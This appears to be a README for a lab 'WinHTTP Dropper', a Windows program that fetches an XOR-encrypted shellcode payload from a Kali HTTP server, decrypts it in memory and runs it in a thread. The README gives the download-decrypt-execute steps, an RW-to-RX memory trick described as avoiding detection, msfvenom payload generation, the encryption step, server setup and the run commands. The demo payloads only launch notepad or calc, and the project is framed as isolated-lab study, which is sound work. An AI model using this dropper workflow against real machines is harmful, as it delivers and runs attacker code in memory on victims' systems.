# WinHTTP Dropper

Windows HTTP Dropper that retrieves XOR encrypted x64 payload from kali python http-server, decrypts it in memory, and executes it in a thread.

The lab uses `notepad.exe` payload.

## Lab setup

- Windows 10 x64 Virtual Machine
- Visual Studio Build Tools with MSVC and Windows SDK
- Kali Virtual Machine
- Python3 Kali
- MSFvenom Kali
- Both virtual machines are must be able to reach each other (before running, recheck it via - ping)

## How it works

1. `WinHttpOpen` creates HTTP session.
2. `WinHttpConnect` connects to the Kali.
3. `WinHttpOpenRequest` creates a `GET` request.
4. `WinHttpSendRequest` sends the request.
5. `WinHttpReceiveResponse` receives the response.
6. `WinHttpQueryHeaders` checks for HTTP status `200`.
7. `WinHttpReadData` reads the encrypted payload.
8. The payload is decrypted with XOR key `0x5A`.
9. `VirtualAlloc` allocates RW memory in order to avoid anomaly.
10. `memcpy` copies the payload.
11. `VirtualProtect` changes the memory to RX.
12. `CreateThread` starts execution.

## Build

```powershell
cl /std:c++20 /EHsc /W4 downloader.cpp /Fe:downloader.exe
```

## Prepare the payload on Kali

```bash
mkdir -p ~/http-dropper
cd ~/http-dropper
```

Generate `notepad` payload:

```bash
msfvenom -p windows/x64/exec CMD=notepad.exe EXITFUNC=thread -f raw -o notepad.bin
```

Encrypt it:

```bash
python3 xor_encrypt.py notepad.bin notepad.xor 0x5A
```

Start python HTTP server:

```bash
python3 -m http.server 8050
```

## Run the downloader.exe

On the Windows:

```powershell
downloader.exe &lt;kali-ip&gt; &lt;port&gt; &lt;path&gt; &lt;size&gt;
```

Example:

```powershell
downloader.exe 192.168.56.107 8050 /notepad.xor 279
```
You must at least change ip address to match your own virtual machine. To check it run the command (see eth0)
 ```bash
ip a
```
If the payload size is different, use the exact size printed on kali.

## Another payload

Example with `calc.exe`:

```bash
msfvenom -p windows/x64/exec CMD=calc.exe EXITFUNC=thread -f raw -o calc.bin
python3 xor_encrypt.py calc.bin calc.xor 0x5A
python3 -m http.server 8050
```

Run:

```powershell
./downloader.exe 192.168.56.107 8050 /calc.xor ACTUAL_SIZE(calc.xor)
```

Use only known payloads in an isolated Virtual Machine lab!!!!

## Demo

![HTTP Dropper Demo](demo.gif)